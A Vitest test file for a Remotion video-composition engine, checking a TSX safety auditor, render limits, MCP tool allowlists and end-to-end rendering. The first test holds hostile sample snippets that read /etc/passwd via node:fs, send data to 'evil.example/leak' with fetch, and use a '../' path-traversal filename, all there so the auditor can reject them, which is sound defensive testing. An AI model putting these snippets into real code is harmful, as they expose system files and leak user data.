import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import {
  auditRemotionTsxSafety,
  DEFAULT_REMOTION_STARTER_TSX,
  validateRemotionRenderBounds,
} from '../../../shared/creativeRuntime/remotion'
import { buildEditorMcpSessionToolPolicy } from '../editor/editorMcpSession'
import { CreativeRuntimeService, findRemotionInstall } from './CreativeRuntimeService'
import { createCreativeRuntimeMcpExtension } from './CreativeRuntimeMcpExtension'
import { RemotionCompositionEngine } from './RemotionCompositionEngine'
import { runFfmpegResult } from '../audio/ffmpeg'

const tempDirs: string[] = []

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix))
  tempDirs.push(dir)
  return dir
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!
    fs.rmSync(dir, { recursive: true, force: true })
  }
})

describe('RemotionCompositionEngine — contratos, segurança e política MCP', () => {
  it('audita segurança de código TSX bloqueando Node, rede externa, eval, imports externos e path traversal', () => {
    const clean = auditRemotionTsxSafety(DEFAULT_REMOTION_STARTER_TSX, {
      'Theme.ts': 'export const accent = "#ff5a36"',
    })
    expect(clean.safe).toBe(true)
    expect(clean.violations).toEqual([])

    const withTransitions = auditRemotionTsxSafety(`
      import React from 'react'
      import { AbsoluteFill, staticFile, OffthreadVideo } from 'remotion'
      import { TransitionSeries } from '@remotion/transitions'
      import { fade } from '@remotion/transitions/fade'
      import { theme } from './Theme'
      export default function Main() { return <AbsoluteFill /> }
    `)
    expect(withTransitions.safe).toBe(true)

    const maliciousNode = auditRemotionTsxSafety(`
      import fs from 'node:fs'
      export default function Bad() { return <div>{fs.readFileSync('/etc/passwd')}</div> }
    `)
    expect(maliciousNode.safe).toBe(false)
    expect(maliciousNode.violations.length).toBeGreaterThan(0)

    const maliciousNetwork = auditRemotionTsxSafety(`
      import React from 'react'
      export default function Bad() {
        fetch('https://evil.example/leak')
        return null
      }
    `)
    expect(maliciousNetwork.safe).toBe(false)

    const maliciousExtraPath = auditRemotionTsxSafety(DEFAULT_REMOTION_STARTER_TSX, {
      '../escape.tsx': 'export const x = 1',
    })
    expect(maliciousExtraPath.safe).toBe(false)

    const disallowedPkg = auditRemotionTsxSafety(`
      import axios from 'axios'
      export default function Bad() { return <div>{String(Boolean(axios))}</div> }
    `)
    expect(disallowedPkg.safe).toBe(false)
  })

  it('valida limites de resolução, FPS e frameCount permitindo clipes completos e bloqueando excessos', () => {
    const ok = validateRemotionRenderBounds({ width: 1920, height: 1080, fps: 24, durationSec: 10 })
    expect(ok.frameCount).toBe(240)
    expect(ok.width).toBe(1920)

    const fullClip = validateRemotionRenderBounds({ width: 1920, height: 1080, fps: 30, durationSec: 300 })
    expect(fullClip.frameCount).toBe(9000)

    expect(() => validateRemotionRenderBounds({ width: 8000, height: 1080, fps: 24, durationSec: 2 })).toThrow(
      /REMOTION_LIMIT_EXCEEDED/,
    )
    expect(() => validateRemotionRenderBounds({ width: 1920, height: 1080, fps: 24, durationSec: 901 })).toThrow(
      /REMOTION_LIMIT_EXCEEDED/,
    )
    expect(() => validateRemotionRenderBounds({ width: 1920, height: 1080, fps: 60, durationSec: 700 })).toThrow(
      /REMOTION_LIMIT_EXCEEDED/,
    )
  })

  it('expõe ferramentas Remotion na allowlist do Editor MCP e nega escrita em modo consulta', () => {
    const execPolicy = buildEditorMcpSessionToolPolicy({
      autonomyMode: 'autonomous_direction',
      interactiveChat: true,
    })
    expect(execPolicy.allowedTools).toContain('render_remotion_video')
    expect(execPolicy.allowedTools).toContain('list_remotion_compositions')
    expect(execPolicy.allowedTools).toContain('get_remotion_composition')

    const consultPolicy = buildEditorMcpSessionToolPolicy({
      autonomyMode: 'assisted',
      consultationTurn: true,
    })
    expect(consultPolicy.allowedTools).toContain('list_remotion_compositions')
    expect(consultPolicy.allowedTools).toContain('get_remotion_composition')
    expect(consultPolicy.allowedTools).not.toContain('render_remotion_video')
  })

  it('bloqueia title_overlay sem fundo transparente antes de iniciar o render', async () => {
    const home = makeTempDir('atlas-remotion-unit-')
    const runtime = new CreativeRuntimeService({ runtimeHomeOverride: home })
    const engine = new RemotionCompositionEngine(runtime)

    const res = await engine.renderComposition({
      compositionId: 'bad_title',
      projectId: 'proj_test',
      title: 'Título opaco proibido',
      tsxSource: DEFAULT_REMOTION_STARTER_TSX,
      durationSec: 2,
      compositionRole: 'title_overlay',
      transparentBackground: false,
      outputFormat: 'mp4_h264',
      autoImportToEditor: false,
      runtimeHomeOverride: home,
    })
    expect(res.ok).toBe(false)
    expect(res.error).toContain('TITLE_ALPHA_REQUIRED')
  })

  it('omite previewUrl Base64 em list_remotion_compositions no MCP e usa fallback leve preview_strip.jpg em get_remotion_composition quando PNG 1080p é grande', async () => {
    const home = makeTempDir('atlas-remotion-mcp-payload-')
    const runtime = new CreativeRuntimeService({ runtimeHomeOverride: home })
    const engine = new RemotionCompositionEngine(runtime)
    const projectId = 'proj_heavy_previews'
    const remotionDir = engine.resolveRemotionDir(projectId, 'default', home)

    const fakeLargePng = Buffer.concat([
      Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
      Buffer.alloc(2 * 1024 * 1024, 0x41),
    ])
    const fakeSmallJpg = Buffer.concat([
      Buffer.from([0xff, 0xd8, 0xff, 0xe0]),
      Buffer.alloc(12 * 1024, 0x42),
      Buffer.from([0xff, 0xd9]),
    ])

    for (const compId of ['opening_base', 'climax_cavalry', 'title_overlay', 'ending_seal']) {
      const dir = path.join(remotionDir, `${compId}_v1`)
      const srcDir = path.join(dir, 'src')
      fs.mkdirSync(srcDir, { recursive: true })
      const tsxPath = path.join(srcDir, 'Composition.tsx')
      const inputPropsPath = path.join(dir, 'inputProps.json')
      const manifestPath = path.join(dir, 'remotion.manifest.json')
      const outputPath = path.join(dir, `${compId}_v1.mp4`)
      const previewFramePath = path.join(dir, 'preview_frame.png')
      const previewStripPath = path.join(dir, 'preview_strip.jpg')

      fs.writeFileSync(tsxPath, DEFAULT_REMOTION_STARTER_TSX, 'utf8')
      fs.writeFileSync(inputPropsPath, '{}', 'utf8')
      fs.writeFileSync(outputPath, 'fake-mp4', 'utf8')
      fs.writeFileSync(previewFramePath, fakeLargePng)
      fs.writeFileSync(previewStripPath, fakeSmallJpg)
      fs.writeFileSync(
        manifestPath,
        JSON.stringify(
          {
            compositionId: compId,
            version: 1,
            title: `Composição ${compId}`,
            projectId,
            editorProjectId: projectId,
            runId: 'default',
            engine: 'remotion_react_tsx',
            outputPath,
            sourceProjectDir: dir,
            manifestPath,
            tsxPath,
            inputPropsPath,
            previewFramePath,
            previewStripPath,
            width: 1920,
            height: 1080,
            fps: 30,
            frameCount: 150,
            durationSec: 5,
            hasAlpha: false,
            outputFormat: 'mp4_h264',
            compositionRole: 'full_frame',
            fileSizeBytes: 8,
            sha256: 'abc',
            renderElapsedMs: 1000,
            remotionVersion: '4.0.552',
            mediaBindings: [],
            extraFileNames: [],
            artisticRationale: null,
            editorAssetId: null,
            renderedAt: '2027-01-02T00:00:00.000Z',
            editable: true,
          },
          null,
          2,
        ),
        'utf8',
      )
    }

    const noPreviewList = engine.listCompositions({
      projectId,
      runtimeHomeOverride: home,
      includePreviewUrl: false,
    })
    expect(noPreviewList).toHaveLength(4)
    expect(noPreviewList.every((item) => item.previewUrl === null)).toBe(true)

    const ext = createCreativeRuntimeMcpExtension({
      runtimeService: runtime,
      remotionEngine: engine,
      runtimeHomeOverride: home,
    })
    const mcpList = await ext.execute('list_remotion_compositions', { projectId })
    expect(mcpList.status).toBe('ok')
    const serializedList = JSON.stringify(mcpList)
    expect(serializedList).not.toContain('data:image/')
    expect(Buffer.byteLength(serializedList, 'utf8')).toBeLessThan(16 * 1024)
    const compositions = (mcpList.data as { compositions: Array<Record<string, unknown>> }).compositions
    expect(compositions).toHaveLength(4)
    expect(compositions.every((item) => !('previewUrl' in item))).toBe(true)

    const mcpGet = await ext.execute('get_remotion_composition', {
      projectId,
      compositionId: 'opening_base',
    })
    expect(mcpGet.status).toBe('ok')
    expect(mcpGet.mcpImages).toHaveLength(1)
    expect(mcpGet.mcpImages?.[0]?.mimeType).toBe('image/jpeg')
    expect(Buffer.byteLength(JSON.stringify(mcpGet), 'utf8')).toBeLessThan(100 * 1024)
  })
})

const sharedRuntime = new CreativeRuntimeService()
const installedRemotion = findRemotionInstall(sharedRuntime.getPaths())
const hasRealRemotionAndChrome = Boolean(
  installedRemotion &&
    installedRemotion.hasBundler &&
    installedRemotion.hasRenderer &&
    sharedRuntime.getSnapshot({ skipExternalProbes: true }).hardware.chromiumAvailable,
)

describe.skipIf(!hasRealRemotionAndChrome)('RemotionCompositionEngine — renderização real ponta a ponta', () => {
  it(
    'renderiza composição MP4 H.264 com mídia real vinculada via staticFile, gera prévia visual, lista, lê e remove versão',
    async () => {
      const workHome = makeTempDir('atlas-remotion-e2e-mp4-')
      const mediaDir = makeTempDir('atlas-remotion-media-')
      const samplePng = path.join(mediaDir, 'stage_cover.png')
      await runFfmpegResult(
        [
          '-hide_banner',
          '-loglevel',
          'error',
          '-y',
          '-f',
          'lavfi',
          '-i',
          'color=c=#2b4c7e:s=320x180:d=0.1',
          '-frames:v',
          '1',
          samplePng,
        ],
        { timeoutMs: 15_000, label: 'FFmpeg · Test Cover PNG' },
      )

      const prevEnv = process.env.ATLAS_REMOTION_ENV_DIR
      process.env.ATLAS_REMOTION_ENV_DIR = installedRemotion!.envDir
      try {
        const runtime = new CreativeRuntimeService({ runtimeHomeOverride: workHome })
        const engine = new RemotionCompositionEngine(runtime)

        const tsxSource = `
          import React from 'react'
          import { AbsoluteFill, Img, interpolate, spring, staticFile, useCurrentFrame, useVideoConfig } from 'remotion'

          export default function Main({ headline, atlas }: { headline?: string; atlas?: { media?: Record<string, string> } }) {
            const frame = useCurrentFrame()
            const { fps } = useVideoConfig()
            const scale = interpolate(spring({ frame, fps }), [0, 1], [1.08, 1])
            const cover = atlas?.media?.cover
            return (
              <AbsoluteFill style={{ backgroundColor: '#121010', justifyContent: 'center', alignItems: 'center' }}>
                {cover ? (
                  <Img src={staticFile(cover)} style={{ width: '100%', height: '100%', objectFit: 'cover', transform: \`scale(\${scale})\` }} />
                ) : null}
                <div style={{ position: 'absolute', color: '#ffffff', fontSize: 40, fontWeight: 700, textShadow: '0 3px 12px rgba(0,0,0,0.7)' }}>
                  {headline || 'Remotion Atlas'}
                </div>
              </AbsoluteFill>
            )
          }
        `

        const result = await engine.renderComposition(
          {
            compositionId: 'e2e_scene_edit',
            projectId: 'proj_remotion_e2e',
            title: 'Cena editada com Remotion',
            tsxSource,
            inputProps: { headline: 'Atlas + Remotion' },
            mediaBindings: [{ alias: 'cover', filePath: samplePng }],
            width: 640,
            height: 360,
            fps: 12,
            durationSec: 1,
            transparentBackground: false,
            compositionRole: 'full_frame',
            outputFormat: 'mp4_h264',
            includeAudio: false,
            autoImportToEditor: false,
            runtimeHomeOverride: workHome,
          },
          { authorizedInputRoots: [mediaDir], maxRenderTimeoutMs: 120_000 },
        )

        expect(result.ok, result.error).toBe(true)
        expect(result.manifest).toBeTruthy()
        expect(fs.existsSync(result.manifest!.outputPath)).toBe(true)
        expect(result.manifest!.previewFramePath && fs.existsSync(result.manifest!.previewFramePath)).toBe(true)
        expect(result.manifest!.previewStripPath && fs.existsSync(result.manifest!.previewStripPath)).toBe(true)
        expect(result.inspection?.probedWidth).toBe(640)
        expect(result.inspection?.probedHeight).toBe(360)
        expect(result.inspection?.nonBlankVerified).toBe(true)

        const list = engine.listCompositions({ projectId: 'proj_remotion_e2e', runtimeHomeOverride: workHome })
        expect(list).toHaveLength(1)
        expect(list[0]!.compositionId).toBe('e2e_scene_edit')
        expect(list[0]!.mediaCount).toBe(1)

        const detail = engine.getComposition({
          projectId: 'proj_remotion_e2e',
          compositionId: 'e2e_scene_edit',
          runtimeHomeOverride: workHome,
        })
        expect(detail?.tsxSource).toContain('staticFile(cover)')
        expect(detail?.inputProps).toEqual({ headline: 'Atlas + Remotion' })

        // Confirma despacho via extensão MCP (list + get)
        const ext = createCreativeRuntimeMcpExtension({
          runtimeService: runtime,
          remotionEngine: engine,
          runtimeHomeOverride: workHome,
        })
        const mcpList = await ext.execute('list_remotion_compositions', { projectId: 'proj_remotion_e2e' })
        expect(mcpList.status).toBe('ok')
        expect((mcpList.data as { count: number }).count).toBe(1)

        const mcpGet = await ext.execute('get_remotion_composition', {
          projectId: 'proj_remotion_e2e',
          compositionId: 'e2e_scene_edit',
        })
        expect(mcpGet.status).toBe('ok')
        expect(mcpGet.mcpImages && mcpGet.mcpImages.length).toBeGreaterThan(0)

        const del = engine.deleteComposition({
          projectId: 'proj_remotion_e2e',
          compositionId: 'e2e_scene_edit',
          runtimeHomeOverride: workHome,
        })
        expect(del.deleted).toBe(1)
      } finally {
        if (prevEnv === undefined) delete process.env.ATLAS_REMOTION_ENV_DIR
        else process.env.ATLAS_REMOTION_ENV_DIR = prevEnv
      }
    },
    120_000,
  )

  it(
    'renderiza título transparente WebM VP9 Alpha aprovado pelo controle de qualidade alfa',
    async () => {
      const workHome = makeTempDir('atlas-remotion-e2e-alpha-')
      const prevEnv = process.env.ATLAS_REMOTION_ENV_DIR
      process.env.ATLAS_REMOTION_ENV_DIR = installedRemotion!.envDir
      try {
        const runtime = new CreativeRuntimeService({ runtimeHomeOverride: workHome })
        const engine = new RemotionCompositionEngine(runtime)

        const result = await engine.renderComposition(
          {
            compositionId: 'e2e_alpha_title',
            projectId: 'proj_remotion_alpha',
            title: 'Título Transparente',
            tsxSource: DEFAULT_REMOTION_STARTER_TSX,
            inputProps: { headline: 'Daniel de Jesus', subtitle: 'Ao Vivo', accentColor: '#ff5a36' },
            width: 640,
            height: 360,
            fps: 12,
            durationSec: 1,
            transparentBackground: true,
            compositionRole: 'title_overlay',
            outputFormat: 'webm_vp9_alpha',
            autoImportToEditor: false,
            runtimeHomeOverride: workHome,
          },
          { maxRenderTimeoutMs: 120_000 },
        )

        expect(result.ok, result.error).toBe(true)
        expect(result.manifest?.hasAlpha).toBe(true)
        expect(result.titleAlphaQuality?.verified).toBe(true)
        expect(result.titleAlphaQuality?.clean).toBe(true)
        expect(result.inspection?.nonBlankVerified).toBe(true)

        // Título com placa opaca de tela cheia deve ser reprovado pelo controle alfa
        const badTitle = await engine.renderComposition(
          {
            compositionId: 'e2e_bad_opaque_title',
            projectId: 'proj_remotion_alpha',
            title: 'Título com mancha opaca',
            tsxSource: `
              import React from 'react'
              import { AbsoluteFill } from 'remotion'
              export default function BadTitle() {
                return (
                  <AbsoluteFill style={{ backgroundColor: '#111111', justifyContent: 'center', alignItems: 'center' }}>
                    <span style={{ color: '#fff', fontSize: 48 }}>Texto</span>
                  </AbsoluteFill>
                )
              }
            `,
            width: 640,
            height: 360,
            fps: 12,
            durationSec: 0.5,
            transparentBackground: true,
            compositionRole: 'title_overlay',
            outputFormat: 'webm_vp9_alpha',
            autoImportToEditor: false,
            runtimeHomeOverride: workHome,
          },
          { maxRenderTimeoutMs: 120_000 },
        )
        expect(badTitle.ok).toBe(false)
        expect(badTitle.error).toContain('TITLE_ALPHA_QUALITY_FAILED')
        expect(badTitle.titleAlphaQuality?.clean).toBe(false)
      } finally {
        if (prevEnv === undefined) delete process.env.ATLAS_REMOTION_ENV_DIR
        else process.env.ATLAS_REMOTION_ENV_DIR = prevEnv
      }
    },
    120_000,
  )
})
